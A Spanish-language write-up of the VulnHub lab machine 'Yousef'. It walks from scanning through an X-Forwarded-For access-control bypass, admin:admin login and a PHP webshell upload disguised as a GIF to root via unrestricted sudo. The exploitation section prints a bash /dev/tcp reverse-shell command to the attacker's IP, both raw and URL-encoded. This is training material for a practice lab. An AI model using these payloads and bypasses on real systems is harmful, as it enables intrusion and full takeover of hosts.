---
tags:
  - Writeup
  - Vulnhub
tipo: writeup
plataforma: Vulnhub
creador: y0usef
dificultad: Fácil
so: Linux
estado: Completada
---

## Resumen ejecutivo

La máquina expone dos servicios: SSH (puerto 22, OpenSSH 6.6.1p1) y HTTP (puerto 80, Apache 2.4.10), ambos con versiones antiguas y potencialmente vulnerables. El vector de acceso inicial parte de la enumeración web, donde se descubre el directorio `adminstration`, protegido mediante una restricción de acceso por IP que puede evadirse falsificando la cabecera `X-Forwarded-For: 127.0.0.1`. Una vez eludida esta protección, el uso de credenciales débiles (`admin:admin`) permite acceder al panel de administración. Dentro de este panel, la funcionalidad de subida de archivos valida el tipo de archivo únicamente por el encabezado `Content-Type`, lo que permite subir una webshell PHP haciéndola pasar por un GIF, obteniendo así ejecución remota de comandos (RCE) y una reverse shell como `www-data`. En la fase de post-explotación se localiza, dentro del home del usuario `yousef`, un archivo `user.txt` que en realidad contiene credenciales codificadas en Base64 (`yousef:yousef123`), permitiendo el movimiento lateral hacia esa cuenta. Finalmente, la escalada de privilegios es trivial: `sudo -l` revela que el usuario `yousef` puede ejecutar `ALL` los comandos como root (proporcionando su contraseña), por lo que basta con `sudo su` para obtener acceso root. La dificultad **Fácil** asignada se justifica por la ausencia de técnicas avanzadas: toda la cadena de ataque se basa en una evasión de control de acceso por cabecera HTTP, credenciales por defecto, una validación de subida de archivos trivialmente burlable y una configuración de `sudoers` sin restricciones.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| y0usef | Yousef | Fácil | VulnHub |

## Hosts discovery (descubrimiento de hosts)

```bash
❯ nmap -sn 192.168.0.0/24 | grep "Nmap scan"
Nmap scan report for 192.168.0.1
Nmap scan report for yousef-VirtualBox (192.168.0.149)
Nmap scan report for navi (192.168.0.131)
```

## Enumeración

```bash
# Nmap 7.99 scan initiated Mon Jun  8 16:40:36 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.149
Nmap scan report for yousef-VirtualBox (192.168.0.149)
Host is up, received arp-response (0.00028s latency).
Scanned at 2026-06-08 16:40:36 -04 for 7s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 d8:e0:99:8c:76:f1:86:a3:ce:09:c8:19:a4:1d:c7:e1 (DSA)
| ssh-dss AAAAB3NzaC1kc3MAAACBAMz0EIQbXnFjhwcUPhkAKoei8vkeeOxMJtSpyouLLa9Oj/Ef21laXvRGWDWLKb8jc6d0h2BONMIKGCMrd9J+Js4lSDeHFGOLzpUzaX7NInNNQmvnlqOKiEBdxcvaETNIzjE/8KkZ/Szsc1KDymk2Aflic8j/p21bHygRrMvwKt7VAAAAFQD0qScKxCSG8wEI0QfXtw9lmu220wAAAIEAhyfMWnoz0x2SFqs+vP9UvwAwJLnv30ttJ3hmsvZz05lro0AROqB7rDf5/C24VhcZHDa6V7mRbuMjWra+OdpSte3AqNSo3/T1Mu1KKH3a1HkmCARg9a0HP0CM5fz4Liq+klK3tyu5iPa5xU71INBkedq0O5jJh4SH8wjT+Bt8Mn4AAACAbne62asZcSdYGhJwT7A6pPLlJwh3OddvUGXapt6Nb9oNnK6LLo98bXKFkb4ZcbrE89t9AE0uw9ReoZgGB0/SzLt+O02P3Wk3nuHmoZqoBONVIhIPsPX83RoJHHZvv0zgh//2J60rojUwkGqCpaj3Z5GquxsgEX7blz2CrE0NBFc=
|   2048 82:b0:20:bc:04:ea:3f:c2:cf:73:c3:d4:fa:b5:4b:47 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDEVCDq0YQD6se02fjbvSkNq52KYNqR41J1z62oQBy6Y6UAGbUkQf0hsQRhMtX32W6lLkk6Uix4iK0Y4tGj2daQtUzH8CGT9ad9WpMHv7gmBCh5RN96txkr2CjnIbQRI9k2LAewbtEfLh47oeWEQ5CvtAeAEqlSdVQ5+dHh2cYe5utMQuPuRzuH9sx60+AT5Narwlt1k85WKg/U/cnDt4NXxuox59E2XR1hnPuxXzqEIIMTRQI/S7i8DesbOkYRZrIJt6K8PvyW56dlHPTv+6QRgaqqfXmVeDmPhYL6tcgf1QmiT4/qCyUFUgSMjA9uQGbMJ/TMbVXkfuZsBcamO9p/
|   256 03:4d:b0:70:4d:cf:5a:4a:87:c3:a5:ee:84:cc:aa:cc (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCmdcq7adrCZddolRfs7wwmD8Dp+lCPCEguoTWqsW8RokH942KDFGWuY3DmbaujF24XPcZ3jrbSucYi6qYvVQT4=
|   256 64:cd:d0:af:6e:0d:20:13:01:96:3b:8d:16:3a:d6:1b (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICdQOPO/7pOuWETV6Pu59wiu0RMc/GEECB+w3bW5IBmf
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.10 ((Ubuntu))
|_http-server-header: Apache/2.4.10 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:AE:57:AD (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Jun  8 16:40:43 2026 -- 1 IP address (1 host up) scanned in 7.04 seconds

```

| Vector | Servicio (Puerto) | Versión             | Qué permite                           | Qué intentar        | Notas |
| ------ | ----------------- | ------------------- | ------------------------------------- | -------------------- | ----- |
| 1      | ssh (22)          | OpenSSH 6.6.1p1     | Acceso autenticado a la máquina       | Buscar credenciales |       |
| 2      | http (80)         | Apache httpd 2.4.10 | Gran abanico de verificabilidades web |                      |       |

Las versiones de los servicios son antiguas y cuentan con bastantes vulnerabilidades, lo que puede ser útil a futuro de cara al ataque.

### HTTP

Al entrar a la página podemos ver el siguiente mensaje

![](imagenes/1.png)

Luego de analizar un poco la web y no encontrar nada decidí revisar el escaneo de `gobuster` que estaba corriendo en segundo plano

#### Wapalyzer

Las versiones de las tecnologías empleadas por el aplicativo, al igual que los servicios, son bastante antiguas, lo que da pie a diferentes vulnerabilidades

![](imagenes/2.png)

#### Directorios y archivos encontrados

```bash
adminstration/       (Status: 403) [Size: 75]
icons/               (Status: 403) [Size: 294]
index.php/           (Status: 200) [Size: 791]
server-status/       (Status: 403) [Size: 302]
wp-forum.phps/       (Status: 403) [Size: 302]
```

El directorio más interesante a primera vista es `adminstration`, por lo que procedo a enumerarlo

```bash
index.php            (Status: 403) [Size: 75]
users                (Status: 301) [Size: 328] [--> http://192.168.0.149/adminstration/users/]
upload               (Status: 301) [Size: 329] [--> http://192.168.0.149/adminstration/upload/]
include              (Status: 301) [Size: 330] [--> http://192.168.0.149/adminstration/include/]
logout               (Status: 301) [Size: 329] [--> http://192.168.0.149/adminstration/logout/]
bootstrap            (Status: 301) [Size: 332] [--> http://192.168.0.149/adminstration/bootstrap/]
```

Luego de revisar los directorios encontrados no pude recopilar información útil

#### Cabeceras para bypass de IP/proxy

Luego de probar varias cosas y no conseguir resultados decidí preguntarle a Claude y este me recomendó probar con **Cabeceras para bypass de IP/proxy**.

Las **"cabeceras para bypass de IP/proxy"** son metadatos HTTP (como `X-Forwarded-For`) que los servidores proxy añaden a las peticiones web. Se utilizan para modificar, suplantar o identificar la dirección IP del cliente original frente a la aplicación web de destino.

##### El escenario

Muchos paneles de administración están configurados para permitir acceso **solo desde localhost o la red interna**. En Apache esto se ve así en el `httpd.conf` o `.htaccess`:

```apache
<Directory "/var/www/html/admin">
    Require ip 127.0.0.1
    Require ip 192.168.1.0/24
</Directory>
```

Entonces Apache compara la IP del cliente contra esa lista. Si no coincide → 403.

##### El problema: proxies y balanceadores

En arquitecturas reales, el flujo normal es:

```
Cliente → Balanceador/Proxy → Apache
```

El proxy reenvía la petición, pero la IP que Apache ve es la del proxy, no la del cliente original. Para solucionar esto, los proxies agregan cabeceras que informan la IP real:

```
X-Forwarded-For: 203.0.113.42
X-Real-IP: 203.0.113.42
```

Algunos módulos y aplicaciones leen estas cabeceras para obtener la IP "real" del cliente.

##### La vulnerabilidad

Si el servidor o la aplicación **confía ciegamente** en esas cabeceras para tomar decisiones de acceso, cualquiera puede falsificarlas:

```http
GET /admin/ HTTP/1.1
Host: victima.com
X-Forwarded-For: 127.0.0.1   ← tú lo pones, el servidor lo cree
```

El servidor lee `X-Forwarded-For`, ve `127.0.0.1`, piensa que la petición viene de localhost y **concede acceso**.

#### Acceso al panel de login

Para probar esto intercepté la petición con Burp Suite y la modifiqué antes de dejarla pasar, añadiendo `X-Forwarded-For: 127.0.0.1`

![](imagenes/3.png)

De esta forma pude acceder al panel de administración

![](imagenes/4.png)

#### Mantener X-Forwarded-For

Para poder hacer esto tuve que modificar la petición de forma manual; para no tener que hacerlo cada vez que quiera entrar a este panel podemos configurar una regla de `match and replace` en Burp Suite

Para eso nos dirigiremos a `Proxy` → `Options` → `Match and Replace` → `Add` y añadiremos una regla nueva con la siguiente configuración

![](imagenes/5.png)

Ahora hay que dejar el `intercept` de Burp Suite en _off_ para no tener que confirmar de forma manual el paso de cada petición, añadimos una regla de target en Burp Suite que apunte hacia la IP objetivo, y activamos nuestro proxy web para que las peticiones comiencen a pasar por Burp Suite añadiéndoles el `X-Forwarded-For`

#### Acceso a panel de administración

Lo primero que hice en el panel de login fue probar credenciales básicas, dando así con la sencilla combinación `admin:admin`, que me dio acceso al panel de administración

![](imagenes/6.png)

## Explotación

Ya con acceso al panel de administración podemos ver un apartado de subida de archivos que, al intentar subir un archivo PHP malicioso, nos dice "file not allow"

![](imagenes/7.png)

Con esto en cuenta, intercepté la petición con Burp Suite y modifiqué el `Content-type` al de un GIF, consiguiendo así subir el archivo

![](imagenes/8.png)

De esta forma conseguí un RCE

![](imagenes/9.png)

Ya con esto procedo a enviarme un revshell con el siguiente payload en formato URL encode

```bash
# Comando crudo
bash -c "bash -i >& /dev/tcp/192.168.0.131/4444 0>&1"

# URL encode 
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.0.131%2F4444%200%3E%261%22
```

Consiguiendo así acceso a la máquina

```
www-data@yousef-VirtualBox:/var/www/html/adminstration/upload/files$ whoami ; hostname ; hostname -I
www-data
yousef-VirtualBox
192.168.0.149 
```

## Post Explotación

Al explorar la máquina puedo identificar al usuario `yousef`; al dirigirme al directorio `home` puedo ver los siguientes archivos

```
-rw-r--r--  1 root   root     53 Dec  8  2020 user.txt
drwxr-xr-x 18 yousef yousef 4096 Dec  8  2020 yousef
```

El archivo `user.txt` parece ser una flag, pero al momento de leerla podemos ver que contiene una cadena en base 64; al decodificarla podemos ver lo siguiente

```
ssh : 
user : yousef 
pass : yousef123
```

Tenemos las credenciales del usuario `yousef`, por lo que podemos acceder a su cuenta

```
yousef@yousef-VirtualBox:/home$ whoami ; hostname ; hostname -I
yousef
yousef-VirtualBox
192.168.0.149 
```

## Escalada de privilegios

Ya como el usuario `yousef`, lo primero que hago es ejecutar el comando `sudo -l`, topándome con la sorpresa de que podemos ejecutar cualquier comando como root proporcionando la contraseña del usuario `yousef`

```
yousef@yousef-VirtualBox:/home$ sudo -l
Matching Defaults entries for yousef on yousef-VirtualBox:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User yousef may run the following commands on yousef-VirtualBox:
    (ALL : ALL) ALL
```

Con esto en cuenta podemos ejecutar el comando `sudo su` para escalar hacia el usuario root

```
root@yousef-VirtualBox:/home# whoami ; hostname ; hostname -I
root
yousef-VirtualBox
192.168.0.149 
```
